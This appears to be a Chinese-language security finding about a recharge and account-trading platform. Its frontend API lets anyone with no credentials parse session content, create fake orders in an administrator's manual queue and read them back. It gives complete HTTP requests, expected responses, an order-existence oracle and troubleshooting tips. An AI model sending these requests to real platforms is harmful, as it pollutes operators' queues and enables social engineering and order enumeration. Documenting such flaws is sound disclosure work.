# /api/manual-registrations/external 无鉴权写入管理员人工处理队列

## 适用前提
- 目标为自研代充/账号交易平台，前台存在「外部订单人工登记」功能（Spring Boot 风格 JSON API）。
- 零账号、零 Cookie、零 Token。
- `productId=1` 为公开商品接口可取到的有效 id；`platformCode` 取前端枚举 `XIANYU / TAOBAO / JINGDONG / WECHAT / XIAOHONGSHU / OTHER`。

## 请求 1：无鉴权解析 session（前置能力确认）
```http
POST /api/manual-registrations/external/parse-session HTTP/1.1
Host: <api-host>
Content-Type: application/json

{"orderNo":"3312828051275035682","sessionContent":"{\"cookies\":[{\"name\":\"sessionid\",\"value\":\"FAKE1234567890abcdef\"}],\"email\":\"probe@example.com\"}","productId":1,"platformCode":"XIANYU","platformName":"闲鱼"}
```
→ `200 {"code":0,"message":"success","data":{"orderNo":"...","sessionAccount":"probe@example.com","productName":"ChatGPT Plus"}}`
判据：服务端会解析任意人提交的 `sessionContent` 并明确回显识别出的账号，且无任何凭证。

## 请求 2：无鉴权建单（写入型）
```http
POST /api/manual-registrations/external HTTP/1.1
Host: <api-host>
Content-Type: application/json

{"orderNo":"JDprobe2026a","sessionContent":"{\"cookies\":[{\"name\":\"pt_key\",\"value\":\"FAKEJDKEY0001\"}],\"email\":\"probe-own-jd@example.com\"}","productId":1,"platformCode":"JINGDONG","platformName":"京东"}
```
→ `200 {"code":0,"message":"success","data":{"orderNo":"JDprobe2026a","sessionAccount":"probe-own-jd@example.com","productName":"ChatGPT Plus","status":"PENDING","queuePosition":1,"estimatedWaitMinutes":30}}`

关键判据：
- `orderNo` 为随手编造的字符串（外部平台不存在该订单），后端未做任何外部平台真实性校验。
- 记录直接进入人工处理队列（`queuePosition=1`、`PENDING`），即无凭证即可向管理员待办队列投递任意内容。
- 服务端把 `sessionContent` 里的 email 解析成 `sessionAccount` 并回显。

## 请求 3：读回，证明持久化
```http
POST /api/manual-registrations/status HTTP/1.1
Host: <api-host>
Content-Type: application/json

{"orderNo":"JDprobe2026a"}
```
→ `200 {"code":0,"data":{"orderNo":"JDprobe2026a","productName":"ChatGPT Plus","status":"PENDING","queuePosition":1,"estimatedWaitMinutes":30,"submittedAt":"2026-11-11T23:32:52","completedAt":null}}`
判据：`submittedAt` 与提交时刻一致 → 真实落库，不是仅回显。

## 请求 4：阴性对照（证明不是全站无鉴权）
```http
POST /api/admin/manual-registrations/list HTTP/1.1
Host: <api-host>
Content-Type: application/json

{}
```
→ `401 {"code":401,"message":"登录已过期，请重新登录","data":null}`
同域管理端接口确有鉴权，说明上面前台接口的免鉴权是该组接口自身缺陷。

## 附带判据：重复提交 = 订单是否已登记 oracle
对已存在的外部单号再次 `/external` 提交 → `400 {"code":400,"message":"该外部订单已提交登记，请勿重复提交"}`；对新单号 → `code:0`。两态文案/长度可区分，可零成本判断某外部订单是否已被平台登记。

## 常见失败原因
- `/external` 返回 401/403：该站已给这组前台接口加鉴权，本条不成立。
- `/status` 读不回或 `submittedAt` 为空：仅回显未落库，不成立。
- `orderNo` 若被强格式校验（如 19 位数字白名单），改用符合格式的虚构号；`JDprobe2026a` 在实测站点可通过。
- `productId` 不存在 → 400；先从公开商品接口取有效 id。
- 管理端对照若也返回 200，说明命中的是另一套无鉴权后台，与本条结论不同，需重新界定。
- 走会改写响应的代理易得假阴性，必须 `curl --noproxy '*'` 直连。

## 影响边界
- 可无凭证向管理员人工处理队列投递任意条目的「订单 + Session 内容」，造成队列污染/社工面。
- 服务端会解析并回显提交者自己提供的账号字段，但管理端详情页仍受 401 保护；未验证为凭据泄露或存储型 XSS。
- 未发现服务端出站请求：`parse-session` 只做本地字符串解析（自建 HTTP logger 零回连），不构成 SSRF。